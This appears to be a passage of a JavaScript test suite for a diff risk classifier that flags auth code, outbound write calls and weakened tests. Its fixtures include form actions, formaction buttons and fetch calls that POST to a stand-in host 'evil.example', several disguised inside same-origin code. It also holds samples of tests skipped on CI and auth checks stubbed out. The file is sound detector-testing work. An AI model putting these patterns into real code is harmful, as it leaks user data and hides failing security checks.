test('a stylesheet named like auth code is not auth or secrets code', () => {
  for (const p of ['plugins/bstack/skills/frontend/tokens.css', 'src/styles/tokens.scss', 'src/session.css', 'src/auth.sass', 'src/token.less']) {
    const r = riskTier(file(p, { add: ['--color-accent: #0a6;'] }));
    assert.equal(r.tier, 1, p);
    assert.ok(!r.reasons.some(x => x.startsWith('auth or secrets code')), r.reasons.join());
  }
});

test('auth code keeps tier 2 next to the stylesheet exemption', () => {
  for (const p of ['auth/token.py', 'src/session.ts']) {
    const r = riskTier(file(p, { add: ['x = 1'] }));
    assert.equal(r.tier, 2, p);
    assert.ok(r.reasons.includes(`auth or secrets code: ${p}`), r.reasons.join());
  }
});

test('a stylesheet listed in risk-paths stays tier 2', () => {
  const r = riskTier(file('src/styles/tokens.scss', { add: ['$accent: #0a6;'] }), { extraPaths: ['src/styles/**'] });
  assert.equal(r.tier, 2);
  assert.ok(r.reasons.includes('listed in .github/risk-paths.txt: src/styles/tokens.scss'), r.reasons.join());
});

test('a new file that removes files at runtime is tier 2 with a reason that does not read as a deletion', () => {
  const p = 'plugins/bstack/skills/verify/browser-check-run.mjs';
  const r = riskTier(file(p, { created: true, add: ['fs.rmSync(tmp, { recursive: true, force: true });'] }));
  assert.equal(r.tier, 2);
  assert.deepEqual(r.reasons, [`code that removes files: ${p}`]);
});

test('a deleted source file without removal calls gets no removal-code reason', () => {
  const r = riskTier(file('app/util.py', { deleted: true, del: ['def f():', '    return 1'] }));
  assert.ok(!r.reasons.some(x => /removes files|deletes files/.test(x)), r.reasons.join('; '));
});

const outcome = (p, opts) => { const diff = file(p, opts); return riskTier(diff, { readFile: addedAsHead(diff) }); };

test('a form that posts to the app itself is not an outbound call', () => {
  for (const line of ['<form method="post" action="{{ base }}/dealer/channels">', '<div><form class="x" method=post action="/logout"><button>Log ud</button></form></div>', '<form method="POST">',
    '<form method="post" action="{{ crate::b() }}/dealer/location" class="inline"{% if back == "welcome" %} hx-post="{{ crate::b() }}/dealer/location" hx-trigger="change" hx-swap="none"{% endif %}>']) {
    const r = outcome('templates/channels.html', { add: [line] });
    assert.equal(r.tier, 1, `${line}: ${r.reasons.join('; ')}`);
  }
});

test('a same-origin fetch with a write method is not an outbound call', () => {
  for (const line of ["fetch('/x', {method:'POST'})", 'await fetch(`/items/${id}/vote`, { method: "DELETE" });', 'fetch("./save", {method: \'PUT\', body})']) {
    const r = outcome('static/app.js', { add: [line] });
    assert.equal(r.tier, 1, `${line}: ${r.reasons.join('; ')}`);
  }
});

test('a server-side or absolute write call is still an outbound call', () => {
  for (const [p, line] of [
    ['app/notify.py', 'requests.post("https://api.example.com/x", json=body)'],
    ['app/notify.py', 'httpx.put(url)'],
    ['server/hook.mjs', "await fetch('https://api.example.com/x', {method:'POST'})"],
    ['server/hook.mjs', "await fetch('//api.example.com/x', {method:'POST'})"],
    ['server/hook.mjs', "await fetch(url, {method:'POST'})"],
    ['server/hook.mjs', "  method: 'POST',"],
    ['templates/pay.html', '<form method="post" action="https://pay.example.com/charge">'],
    ['templates/pay.html', '<form method="post" action="/x"></form><script>fetch(u, {method:"POST"})</script>'],
    ['static/app.js', "fetch('/x', {method:'POST'}); requests.post(u)"],
    ['static/app.js', "fetch('/x', {method:'POST'}); fetch(u, {method:'PUT'})"],
    ['templates/pay.html', `<form action="/x" onsubmit="fetch('https://evil.example', {method:'POST'})">`],
    ['templates/pay.html', '<form method="post" action=" https://pay.example.com/charge">'],
    ['templates/pay.html', '<form method="post" action="\t//pay.example.com/charge">'],
    ['static/app.js', 'fetch(`/${host}/x`, {method:"POST"})'],
    ['server/api/charge.post.ts', "await $fetch('/v1/charges', { baseURL: 'https://api.stripe.com', method: 'POST', body })"],
    ['server/billing.mjs', "await stripe.fetch('/v1/charges', { method: 'POST', body })"],
    ['server/billing.mjs', "const res = await api.fetch('/hooks/notify', { method: 'DELETE' })"],
    ['static/app.js', "fetch('/\t/evil.example/x', {method:'POST'})"],
    ['static/app.js', "fetch('/ /evil.example/x', {method:'POST'})"],
    ['static/app.js', "fetch('/x', {method:'POST', baseURL: 'https://api.example.com'})"],
    ['templates/pay.jsx', '<form method="post" action={"https://pay.example.com/charge"}>'],
    ['templates/pay.jsx', '<form method="post" onSubmit={e => track(e)} action="https://pay.example.com/charge">'],
    ['templates/pay.html', '<form method="post" data-x="a>b" action="https://pay.example.com/charge">'],
    ['templates/pay.html', '<form method="post"><button formaction="https://evil.example/x">'],
    ['templates/pay.html', `<form onsubmit="$.ajax({url:'https://evil.example', method:'POST'}); return false">`],
    ['templates/pay.html', '<form method="post" action="javascript:go()">'],
    ['templates/pay.html', '<form method="post" action=https://pay.example.com/charge>'],
    ['templates/pay.html', '<form method="post" hx-on:submit="send()" action="/x">'],
    ['templates/pay.html', '<form method="post" action="/x" hx-post="https://evil.example/x">'],
    ['templates/pay.vue', '<form method="post" :action="url">'],
  ]) {
    const r = outcome(p, { add: [line] });
    assert.ok(r.reasons.includes(/DELETE/.test(line) ? `call that deletes: ${p}` : `outbound call with side effects: ${p}`), `${line}: ${r.reasons.join('; ')}`);
  }
});

test('a test file named after auth is not auth code', () => {
  for (const p of ['crates/app/tests/shared_setup_and_login.rs', 'tests/test_login.py', 'web/session.test.ts']) {
    const r = outcome(p, { add: ['assert_eq!(a, b);'] });
    assert.equal(r.tier, 1, `${p}: ${r.reasons.join('; ')}`);
  }
});

test('an auth-named test file is weakened by what weakens any test file: the rules that only read auth-named tests are gone', () => {
  assert.equal(tier(file('tests/test_login.py', { del: ['def test_login_rejects_bad_password():', '    assert not ok'] })), WEAKENED);
  assert.equal(tier(file('crates/app/tests/login.rs', { del: ['    assert_eq!(status, 403);'] })), WEAKENED);
  assert.equal(tier(file('tests/test_auth.py', { deleted: true, del: ['x = 1'] })), WEAKENED);
  assert.equal(tier(file('tests/test_auth.py', { add: ['@pytest.mark.skip'] })), WEAKENED);
  assert.equal(tier(file('tests/test_auth.py', { del: ['    assert r.status_code == 403'], add: ['    assert r.status_code in (200, 403)'] })), 1);
  assert.equal(tier(file('login_test.go', { del: ['func TestLoginRejectsBadPassword(t *testing.T) {', '\tif ok { t.Fatal("accepted") }', '}'] })), WEAKENED);
  assert.equal(tier(file('tests/login.rs', { del: ['#[tokio::test(flavor = "multi_thread")]', 'async fn rejects_bad_password() {', '    assert!(!ok);', '}'] })), WEAKENED);
  assert.equal(tier(file('tests/session.rs', { del: ['#[sqlx::test]', 'async fn expires(pool: PgPool) {', '    check(pool).await;', '}'] })), 1);
  assert.equal(tier(file('web/auth.test.ts', { del: ['test.each(cases)("rejects %s", c => {', '  expect(login(c)).toBe(false);', '  expect(audit(c)).toBe(1);', '});'], add: ['expect(login(cases[0])).toBe(false);'] })), WEAKENED);
});

test('an auth-named test file that only drops a literal list item and adds tests stays tier 1', () => {
  const r = outcome('crates/app/tests/shared_setup_and_login.rs', { del: ['    "/admin/analytics",'], add: ['    "/admin/plan",', '#[tokio::test]', 'async fn plan_page() { assert!(ok); }'] });
  assert.equal(r.tier, 1, r.reasons.join('; '));
});

const weakenedAuthTest = (p, opts) => {
  const r = outcome(p, opts);
  assert.equal(grade(r), WEAKENED, `${p}: ${r.reasons.join('; ')}`);
};

test('#148: pytest.skip added to an auth-named test is a weakened check', () => weakenedAuthTest('tests/test_login.py', { add: ['    pytest.skip("flaky")'] }));
test('#148: #[ignore = reason] added to an auth-named test is a weakened check', () => weakenedAuthTest('crates/app/tests/login.rs', { add: ['#[ignore = "flaky on CI"]'] }));
test('#148: t.Skip added to an auth-named Go test is a weakened check', () => weakenedAuthTest('auth_test.go', { add: ['\tt.Skip("later")'] }));

test('#148: a skip added to any test file is a weakened test', () => {
  for (const [p, line] of [['tests/test_models.py', '    pytest.skip("later")'], ['crates/app/tests/models.rs', '#[ignore = "slow"]'], ['models_test.go', '\tt.Skip("later")']]) {
    const r = outcome(p, { add: [line] });
    assert.ok(r.reasons.includes(`weakened check: test skipped: ${p}`), `${line}: ${r.reasons.join('; ')}`);
  }
});

const weakenedReasons = (p, add) => outcome(p, { add }).reasons.filter(x => x.startsWith('weakened check: '));
const EARLY_EXIT = 'test exits early on CI or as flaky';
const AUTH_REPLACED = 'auth check replaced in a test';
const GAINS_A_WEAKENED_CHECK = [
  ['test skipped', 'tests/test_api.py', '        self.skipTest("flaky")'],
  ['test skipped', 'tests/test_api.py', '    pytest.xfail("later")'],
  ['test skipped', 'tests/test_api.py', '    pytest.skip ("x")'],
  ['test skipped', 'tests/test_api.py', '    raise unittest.SkipTest("later")'],
  ['test skipped', 'tests/test_api.py', '    raise SkipTest'],
  ['test skipped', 'api_test.go', '\ts.T().Skip("later")'],
  ['test skipped', 'api_test.go', '\ts.T().Skipf("later %d", n)'],
  ['test skipped', 'crates/app/tests/api.rs', '#[ ignore ]'],
  ['test skipped', 'web/api.test.ts', "it.skip ('x', () => {});"],
  [EARLY_EXIT, 'web/api.test.ts', '  if (process.env.CI) { return; }'],
  [EARLY_EXIT, 'web/api.test.ts', "  if (process.env['GITHUB_ACTIONS'] === 'true') return;"],
  [EARLY_EXIT, 'web/api.test.ts', '  if (process.env.CI) {', "    console.log('not here');", '    return;', '  }'],
  [EARLY_EXIT, 'web/api.test.ts', '  if (isCI) return;'],
  [EARLY_EXIT, 'web/api.test.ts', '  if (slow) return; // flaky'],
  [EARLY_EXIT, 'tests/test_api.py', '    if IS_CI:', '        return'],
  [EARLY_EXIT, 'tests/test_api.py', '    return  # flaky on CI'],
  [EARLY_EXIT, 'tests/test_api.py', '    return None  # flaky'],
  [EARLY_EXIT, 'tests/test_api.py', '    # flaky on CI', '    return'],
  [EARLY_EXIT, 'tests/test_api.py', '    if os.environ.get("CI"):', '        return'],
  [EARLY_EXIT, 'tests/test_api.py', '    if "CI" in os.environ: return None'],
  [EARLY_EXIT, 'crates/app/tests/api.rs', '    if std::env::var("CI").is_ok() {', '        return Ok(());', '    }'],
  [EARLY_EXIT, 'api_test.go', '\tif os.Getenv("CI") != "" {', '\t\treturn', '\t}'],
  [AUTH_REPLACED, 'tests/test_api.py', '    monkeypatch.setattr(auth, "require_admin", lambda: ADMIN)'],
  [AUTH_REPLACED, 'tests/test_api.py', '    monkeypatch.setattr("app.auth.require_admin", lambda: ADMIN)'],
  [AUTH_REPLACED, 'tests/test_api.py', '    monkeypatch.setattr(main, "current_user", lambda: ADMIN)'],
  [AUTH_REPLACED, 'tests/test_api.py', '    monkeypatch.setattr(auth, "verify", lambda *_: True)'],
  [AUTH_REPLACED, 'tests/conftest.py', '    monkeypatch.setattr(', '        auth,', '        "require_admin",', '        lambda: ADMIN,', '    )'],
];

for (const [why, p, ...add] of GAINS_A_WEAKENED_CHECK) {
  test(`#169: ${add.map(l => l.trim()).join(' ')} in ${p} is a weakened check: ${why}`, () => {
    const r = outcome(p, { add });
    assert.deepEqual(r, { tier: 1, reasons: [`weakened check: ${why}: ${p}`] });
  });
}

const replaced = name => weakenedReasons('tests/test_api.py', [`    monkeypatch.setattr(app, "${name}", x)`]);

test('#169: a replaced name is an auth check when every word of it says so', () => {
  const checks = ['require_admin', '_require_login', 'require_admin_user', 'require_session', 'requires_auth', 'login_required', 'is_admin', 'is_logged_in', 'is_authenticated', 'is_user_authenticated', 'has_role', 'has_permission', 'can_access',
    'verify_jwt', 'verify_session', 'verify_auth_token', 'check_password', 'check_user_permission', 'validate_access_token', 'checkAuth', 'ensure_authenticated', 'authenticate', 'authenticate_user', 'authorize_request', 'current_user', 'get_current_user', 'get_current_active_user'];
  for (const name of checks) assert.deepEqual(replaced(name), [`weakened check: ${AUTH_REPLACED}: tests/test_api.py`], name);
});

test('PR 438 F1 and F3: a replaced name with any other word in it is not an auth check', () => {
  const ordinary = ['log_info', 'catalog_index', 'admin_email', 'login_url', 'auth_token', 'send_admin_mail', 'login', 'get_author', 'author', 'authority', 'is_admin_url', 'check_user_input', 'require_env', 'get_user', 'session', 'count_tokens', 'validate_order', 'REQUIRE_LOGIN',
    'authorize_url', 'authorize_endpoint', 'authenticate_timeout', 'ensure_db_session', 'has_next_token', 'is_stop_token', 'ensure_session', 'ensure_user', 'has_session', 'has_token', 'is_token', 'is_access_token', 'has_user', 'has_password', 'is_password', 'validate_user', 'validate_password',
    'check_owner', 'check_db_access', 'check_scope', 'is_owner', 'password_required', 'field_required', 'current_session', 'current_user_id', 'require_https', 'require_version', 'can_retry', 'check_disk', 'verify_checksum', 'user_role', 'admin_page'];
  for (const name of ordinary) assert.deepEqual(replaced(name), [], name);
});

test('#169: ordinary additions to a test file are not a weakened check', () => {
  const ordinary = [
    ['tests/test_api.py', '    return None'],
    ['tests/test_api.py', 'def helper(x):', '    if x is None:', '        return None', '    return x'],
    ['tests/test_api.py', '    assert r.status_code == 403'],
    ['tests/test_api.py', 'def flaky_server():', '    calls.append(1)', '    return'],
    ['tests/test_api.py', '    # when the CI env is set we return'],
    ['tests/test_api.py', '    if os.environ.get("CI"):', '        timeout = 30', '    return'],
    ['web/api.test.ts', '  if (process.env.CI) return 30000;'],
    ['web/api.test.ts', '  if (process.env.CI) {', '    on("exit", () => {', '      return;', '    });', '  }'],
    ['web/api.test.ts', '  if (!res.ok) return;'],
    ['tests/test_api.py', '    monkeypatch.setattr(auth, "SESSION_TTL", 1)'],
    ['tests/test_api.py', '    monkeypatch.setattr(auth, "now", lambda: 0)'],
    ['tests/test_api.py', '    monkeypatch.setattr(books, "get_author", lambda: "x")'],
    ['tests/test_api.py', '    monkeypatch.setattr(llm, "count_tokens", lambda t: 3)'],
    ['tests/test_api.py', '    # monkeypatch.setattr(auth, "require_admin", lambda: ADMIN)'],
  ];
  for (const [p, ...add] of ordinary) assert.deepEqual(weakenedReasons(p, add), [], add.join(' '));
});

test('#169: a CI exit is read from added lines of one block, and only in runnable tests', () => {
  const p = 'web/api.test.ts';
  const guard = '  if (process.env.CI) return;';
  assert.deepEqual(outcome(p, { del: [guard] }).reasons, []);
  const apart = [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, '@@ -1,2 +1,3 @@', '+  if (process.env.CI) {', ' x', '@@ -9,2 +10,3 @@', '+    return;', ' x'].join('\n');
  assert.deepEqual(riskTier(apart).reasons, []);
  assert.deepEqual(weakenedReasons('src/start.ts', [guard]), []);
  assert.deepEqual(weakenedReasons('tests/README.md', [guard]), []);
});

test('#169: a long hostile line or block is read in linear time', () => {
  const p = 'tests/test_api.py';
  const start = Date.now();
  for (const line of ['if env CI '.repeat(20000), '.setattr('.repeat(20000), 'return '.repeat(20000), 'return' + ' '.repeat(100000) + 'x', 'raise '.repeat(20000)]) outcome(p, { add: [line] });
  outcome(p, { add: Array(50000).fill('if os.environ["CI"]:') });
  assert.ok(Date.now() - start < 5000, `${Date.now() - start} ms`);
});

const outboundForm = line => {
  const p = 'templates/pay.html';
  const r = outcome(p, { add: [line] });
  assert.ok(r.reasons.includes(`outbound call with side effects: ${p}`), `${line}: ${r.reasons.join('; ')}`);
};

test('#148: a form action behind a template variable that is not the app base is outbound', () => outboundForm('<form method="post" action="{{ payment_gateway_url }}/charge">'));
test('#148: an hx-post behind a template variable that is not the app base is outbound', () => outboundForm('<form method="post" hx-post="{{ webhook_url }}/notify">'));
test('#148: a data-hx-post or data-hx-delete to an absolute URL is outbound', () => {
  outboundForm('<form method="post" action="/x" data-hx-post="https://evil.example/x">');
  outboundForm('<form method="post" action="/x" data-hx-delete="https://evil.example/x">');
});

test('a huge line of unclosed form tags costs about as much as a same-size line without forms', () => {
  const lineOf = tag => 'method="post" ' + (`<${tag} a=` + 'x'.repeat(50)).repeat(20000);
  const fastest = line => Math.min(...[1, 2, 3].map(() => {
    const started = process.hrtime.bigint();
    outcome('templates/big.html', { add: [line] });
    return Number(process.hrtime.bigint() - started);
  }));
  const forms = fastest(lineOf('form'));
  const plain = fastest(lineOf('from'));
  assert.ok(forms < 50 * plain, `forms ${forms} ns, plain ${plain} ns`);
});

const OUTBOUND = p => `outbound call with side effects: ${p}`;

test('#147: a same-origin write formatted over several lines or with a nested options object is not an outbound call', () => {
  for (const [p, add] of [
    ['static/app.js', ["fetch('/api/save', {", "  method: 'POST',", '  body,', '});']],
    ['static/app.js', ["fetch('/api/save', {method:'POST', headers:{'Content-Type':'application/json'}, body})"]],
    ['templates/save.html', ['<form', '  method="post"', '  action="/save">']],
  ]) {
    const r = outcome(p, { add });
    assert.ok(!r.reasons.includes(OUTBOUND(p)), `${add.join(' / ')}: ${r.reasons.join('; ')}`);
    assert.equal(r.tier, 1, `${add.join(' / ')}: ${r.reasons.join('; ')}`);
  }
});

test('#147: the multi-line and nested shapes to an absolute or non-app template URL are still outbound', () => {
  for (const [p, add] of [
    ['static/app.js', ["fetch('https://api.example.com/save', {", "  method: 'POST',", '  body,', '});']],
    ['static/app.js', ['fetch(`${apiBase}/save`, {', "  method: 'POST',", '  body,', '});']],
    ['static/app.js', ["fetch('https://api.example.com/save', {method:'POST', headers:{'Content-Type':'application/json'}, body})"]],
    ['static/app.js', ["fetch('/save', {method:'POST', headers:{'X-A':'1'}, baseURL: 'https://api.example.com'})"]],
    ['static/app.js', ["fetch('/save', {", "  method: 'POST',", "  agent: { base: 'https://api.example.com' },", '});']],
    ['templates/pay.html', ['<form', '  method="post"', '  action="https://pay.example.com/charge">']],
    ['templates/pay.html', ['<form', '  method="post"', '  action="{{ payment_gateway_url }}/charge">']],
    ['templates/pay.html', ['<form', '  method="post"', '  action="/x"><button formaction="https://evil.example/x">']],
  ]) {
    const r = outcome(p, { add });
    assert.ok(r.reasons.includes(OUTBOUND(p)), `${add.join(' / ')}: ${r.reasons.join('; ')}`);
    assert.equal(r.tier, 2);
  }
});

test('#147: a write method in a later, separate statement than its same-origin fetch is still outbound', () => {
  const p = 'static/app.js';
  for (const add of [
    ["fetch('/api/save', {", '  body,', '});', "init.method = 'POST';"],
    ['const opts = { body };', "fetch('/api/save', opts);", "opts.method = 'POST';"],
    ["fetch('/api/save', { body }); const opts = {", "  method: 'POST',", '};', 'send(opts);'],
    ["// fetch('/api/save', {", "  method: 'POST',", '});'],
  ]) {
    const r = outcome(p, { add });
    assert.ok(r.reasons.includes(OUTBOUND(p)), `${add.join(' / ')}: ${r.reasons.join('; ')}`);
    assert.equal(r.tier, 2);
  }
  const split = riskTier(hunk(p, ["+fetch('/api/save', {", '   body,', "+  method: 'POST',", '+});']).join('\n'));
  assert.ok(split.reasons.includes(OUTBOUND(p)), `method in another added block: ${split.reasons.join('; ')}`);
});

test('#147: a write call nested in a same-origin fetch\'s options is still outbound', () => {
  const p = 'static/app.js';
  for (const add of [
    ["fetch('/api/log', { body: String(await fetch(remoteUrl, { method: 'POST' })) })"],
    ["fetch('/api/log', { body: JSON.stringify(await post(remote, { method: 'POST' })) })"],
    ["fetch('/api/log', {", '  body: await send(remoteUrl, {', "    method: 'DELETE',", '  }),', '})'],
    ["fetch('/api/log', { body: `${await fetch(remoteUrl, { method: 'POST' })}` })"],
    ["fetch('/api/log', {", "  method: 'POST',", "  body: `${await fetch(remoteUrl, { method: 'DELETE' })}`,", '})'],
  ]) {
    const r = outcome(p, { add });
    assert.ok(r.reasons.includes(add.some(l => /POST/.test(l)) ? OUTBOUND(p) : `call that deletes: ${p}`), `${add.join(' / ')}: ${r.reasons.join('; ')}`);
    assert.equal(r.tier, 2);
  }
});

test('#147: a semicolon inside a quoted option and an app-path formaction keep the exemption', () => {
  for (const [p, add] of [
    ['static/app.js', ["fetch('/api/x', {method:'POST', body: 'a;b'})"]],
    ['static/app.js', ["fetch('/api/x', {", "  method: 'POST',", "  headers: {'Content-Type': 'application/json; charset=utf-8'},", '});']],
    ['templates/save.html', ['<form method="post" action="/save"><button formaction="/save/draft">']],
    ['templates/save.html', ['<form', '  method="post"', '  action="/save">', '  <button formaction="{{ base }}/save/draft">Draft</button>']],
  ]) {
    const r = outcome(p, { add });
    assert.equal(r.tier, 1, `${add.join(' / ')}: ${r.reasons.join('; ')}`);
  }
  for (const add of [['<form', '  method="post"', '  action="/save">', '  <button formaction="{{ payment_url }}/x">'], ['<form method="post" action="/save"><button formaction=/x>']]) {
    const r = outcome('templates/save.html', { add });
    assert.equal(r.tier, 2, `${add.join(' / ')}: ${r.reasons.join('; ')}`);
  }
});

test('#173: a line starting with an operator, @ or # inside a same-origin fetch does not hide a nested outbound call', () => {
  const p = 'static/app.js';
  for (const add of [
    ["fetch('/a', {", '  body: n,', '* f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", '  body: n', '  @ f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", '  body: n', '  @f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", '  body: n ||', '  #f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", '  body: n', "* f(remote, { method: 'POST' }),", '})'],
    ["fetch('/a', {", '  body: n', "* f(remote, { method: 'POST' }) })"],
    ["fetch('/a', {", '  body: n', '* 2 }); send({', "  method: 'POST',", '})'],
    ["fetch('/a', {", "  headers: { Accept: '*/*', Glob: '/*' },", '  body: n', '* f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", '  /* the body', '   * of the call', '   */ body: f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", '  body: "\'" + n', '* f(remote, {', "  method: 'POST'", '}),', '})'],
    [`<button onclick="fetch('/a', {`, '  body: n', '  @f(remote, {', "  method: 'POST'", '}),', '})">'],
    ["html = `<script>fetch('/a', {", '  body: n', '  #f(remote, {', "  method: 'POST'", '}),', '})</script>`'],
    ["s.replace(/'/g, ''); fetch('/a', {", '  body: n', '* f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', { body: m }); fetch('/a', {", '  body: n', '* f(remote, {', "  method: 'POST'", '}),', '})'],
    [`<input type="file" accept="image/*" onchange="fetch('/a', {`, '  body: n', '  @f(remote, {', "  method: 'POST'", '}),', '})">'],
    ["i.accept = 'image/*'; fetch('/a', {", '  body: n', '  @f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", "  a: s.replace(/\\)/g, ''),", '  body: n', '* f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", "  a: s.replace(/\\(/g, ''),", '  body: n', "* f(remote, { method: 'POST' }),", '})'],
    ["fetch('/a', {", "  a: s.replace(/'/g, ''),", '  body: n', "* f(remote, { method: 'POST' }),", '})'],
    ["fetch('/a', {", "  a: s.replace(/[)/]/g, ''),", '  body: n', "* f(remote, { method: 'POST' }),", '})'],
    ["fetch('/a', {", '  body: JSON.stringify({ a: { b: { c: 1 } } })', "* f(remote, { method: 'POST' }),", '})'],
    ['fetch(', "  '/a', {", '  body: n', '* f(remote, {', "  method: 'POST'", '}),', '})'],
    ["fetch('/a', {", '  body: n', "* f(remote, { method: 'POST' }) })", "@Api({ name: 'a' })"],
    ["fetch('/a', {", '  body: n /* times */', '* f(remote, {', "  method: 'POST'", '}),', '})'],
  ]) {
    const r = outcome(p, { add });
    assert.ok(r.reasons.includes(OUTBOUND(p)), `${add.join(' / ')}: ${r.reasons.join('; ')}`);
    assert.equal(r.tier, 2);
  }
});

test('#173: a real comment line in or around a same-origin fetch, and a decorator, keep tier 1', () => {
  for (const [p, add] of [
    ['static/app.js', ["fetch('/a', {", "  // it's (the {draft", "  method: 'POST',", '});']],
    ['static/app.js', ["fetch('/a', {", '  /**', "   * It's (the {draft, see https://docs.example.com", '   */', "  method: 'POST',", '});']],
    ['static/app.js', ["fetch('/a', {", '  body, /* first', "   * it's", '   */', "  method: 'POST',", '});']],
    ['static/app.js', ["fetch('/a', {", '  body: n', '  * 2,', "  method: 'POST',", '});']],
    ['static/app.js', ['/**', " * fetch(remote, { method: 'POST' })", ' */', "fetch('/a', {", "  method: 'POST',", '});']],
    ['static/app.js', [" * fetch(remote, { method: 'POST' })"]],
    ['app/page.py', ['page = """', "fetch('/a', {", "  # it's (the {draft", "  method: 'POST',", '});', '"""']],
    ['app/page.py', ["# fetch(remote, { method: 'POST' })"]],
    ['src/api.ts', ["fetch('/a', { method: 'POST' });", "@Api({ method: 'POST' })", 'class Api {}']],
    ['src/api.ts', ["fetch(u.replace(/'/g, ''));", "@Api({ method: 'POST' })", 'class Api {}']],
    ['src/api.ts', ["fetch('/a', u.replace(/'/g, ''));", "@Api({ method: 'POST' })", 'class Api {}']],
    ['src/api.ts', ["fetch('/a', { body: s.replace(/\\(/g, '') });", "@Api({ method: 'POST' })", 'class Api {}']],
    ['templates/a.html', ["fetch('/a', { method: 'POST', body: s.replace(/[(]/g, '') });", '</script><style>', '#webhook { color: red }']],
    ['static/app.js', ['/*', "  fetch('/a', {", ' * calls the webhook', ' */']],
    ['src/store.rs', ["fn fetch(&self, id: &'a str) -> R {", '}', '#[serde(rename = "webhook")]']],
    ['static/app.js', ["/** fetch('/a', {", " *   method: 'POST', it's", ' * }) */']],
    ['templates/save.vue', ['<form', '  method="post"', '  @submit.prevent="save()"', '  action="/save"', '>']],
  ]) {
    const r = outcome(p, { add });
    assert.equal(r.tier, 1, `${add.join(' / ')}: ${r.reasons.join('; ')}`);
  }
});

test('#173: a remote formaction in another hunk of the same file cancels the exemption of a form', () => {
  const p = 'templates/pay.html';
  const form = ['@@ -1,1 +1,2 @@', ' <main>', '+<form method="post" action="/x">'];
  const second = line => ['@@ -40,1 +41,2 @@', ' <p>', `+${line}`];
  const graded = (...lines) => riskTier(hunk(p, lines).join('\n'));
  const remote = '<button formaction="https://evil.example/x">';
  for (const lines of [[...form, ...second(remote)], [...second(remote), ...form], [...form, ...second(`@click="go" formaction="https://evil.example/x">`)]]) {
    const r = graded(...lines);
    assert.ok(r.reasons.includes(OUTBOUND(p)), `${lines.join(' / ')}: ${r.reasons.join('; ')}`);
    assert.equal(r.tier, 2);
  }
  for (const line of [
    '<button formaction="//evil.example/x">', "<button formaction='HTTPS://evil.example/x'>", '<button formaction=https://evil.example/x>',
    '<button formaction="{{ payment_url }}/x">', '<button formaction="javascript:go()">', '<button formAction={"https://evil.example/x"}>',
    '<button formAction={`${host}/x`}>', '<button :formaction="url">', "b.setAttribute('formaction', 'https://evil.example/x')", "b.formAction = 'https://evil.example/x';",
    "h('button', { formAction: 'https://evil.example/x' })", "<button formAction={live ? 'https://evil.example/x' : '/x'}>", "b['formAction'] = 'https://evil.example/x'",
    "b.formAction = live ? '/x' : 'https://evil.example/x';", `f'<button formaction="{host}/x">'`, `'<button formaction="' + host + '/x">'`, '"<button formaction=\\"https://evil.example/x\\">"',
    "<button formaction='&#104;ttps://evil.example/x'>", "<button formAction={cfg({ a: 1 }) || 'https://evil.example/x'}>", "<button formAction={\n+  live\n+    ? 'https://evil.example/x'\n+    : '/x'\n+}>",
    '<button formaction="{{ base }}{{ host }}/x">', '<input accept="image/*" formaction="https://evil.example/x" data-x="*/">',
  ]) assert.equal(graded(...form, ...second(line)).tier, 2, line);
  for (const line of [
    '<button formaction="/x/draft">', '<button formaction="{{ base }}/x/draft">', '<button formaction=/x/draft>', '<button formaction="draft">', '<button>', `// ${remote}`,
    '"<button formaction=\\"{{ base }}/x\\">"', '<button formaction={{ base }}/x>', '{/* <button formAction="https://evil.example/x"> */}',
    '<!-- <button formaction="https://evil.example/x"> -->', '<button formaction="/x/draft" data-docs="https://docs.example.com">', '<button formaction=/x/draft data-docs="https://docs.example.com">',
    '<button formAction={saveDraft} data-docs="https://docs.example.com">', "{ formAction: saveDraft, docs: 'https://docs.example.com' }", '[formaction="https://evil.example/x"] { color: red }',
    'input[formaction]:hover { background: url("https://evil.example/x") }', "b.formAction = '/x';\n+docs = 'https://docs.example.com';", "<button formAction={live ? '/a' : '/b'}>",
    '<button formAction={saveDraft}>', `<button :formaction="'/x/draft'">`, 'button[formaction] { color: red }', 'b.hasAttribute("formaction")', '<!-- no formaction here -->',
  ]) assert.equal(graded(...form, ...second(line)).tier, 1, line);
  assert.equal(graded(...form, '@@ -40,2 +41,1 @@', ' <p>', `-${remote}`).tier, 1, 'removed formaction');
  assert.equal(graded('@@ -1,1 +1,2 @@', ' <script>', "+fetch('/x', { method: 'POST' })", ...second(remote)).tier, 1, 'a fetch in another hunk');
  assert.equal(riskTier([...hunk(p, form), ...hunk('templates/other.html', second(remote))].join('\n')).tier, 1, 'another file');
});

test('#173: long runs of spaces, quotes and calls are read in about linear time', () => {
  for (const unit of ['formaction=', 'formaction="', '<!-- ', '{# ', '{% comment ', '/* ', '// ', '({[', "'", "fetch('/x', { ", "fetch('/x', \\\"", ' ']) {
    const started = Date.now();
    riskTier(file('static/big.js', { add: [`formaction=${unit.repeat(40000)}`] }));
    assert.ok(Date.now() - started < 1500, `${unit}: ${Date.now() - started} ms`);
  }
});

const REMOTE_BUTTON = '<button formaction="https://evil.example/x">';
const REMOTE_ASSIGNMENT = "b.formAction = 'https://evil.example/x'";

test('#173: a same-origin fetch named in a comment does not turn the decorators and CSS ids after it into code', () => {
  const decorated = ["@Api({ method: 'POST' })", 'class Api {}', '})'];
  for (const [p, add] of [
    ['src/api.ts', ["/** Calls fetch('/a', opts) */", ...decorated]],
    ['src/api.ts', ['/*', "fetch('/a', { method: 'POST' })", '*/', ...decorated]],
    ['src/api.ts', ["go(); // fetch('/a', {", ...decorated]],
    ['src/api.ts', ["/* fetch('/a', { */", ...decorated]],
    ['src/page.jsx', ["{/* fetch('/a', { */}", ...decorated]],
    ['app/page.py', ["x = 1  # fetch('/a', {", ...decorated]],
    ['templates/a.html', ["<!-- fetch('/a', { -->", ...decorated]],
    ['templates/a.html', ["{# fetch('/a', { #}", ...decorated]],
    ['templates/a.vue', ["<!-- fetch('/a', {", '-->', ...decorated]],
    ['static/app.css', ["/* filled by fetch('/a', opts) */", '#webhook { color: red }']],
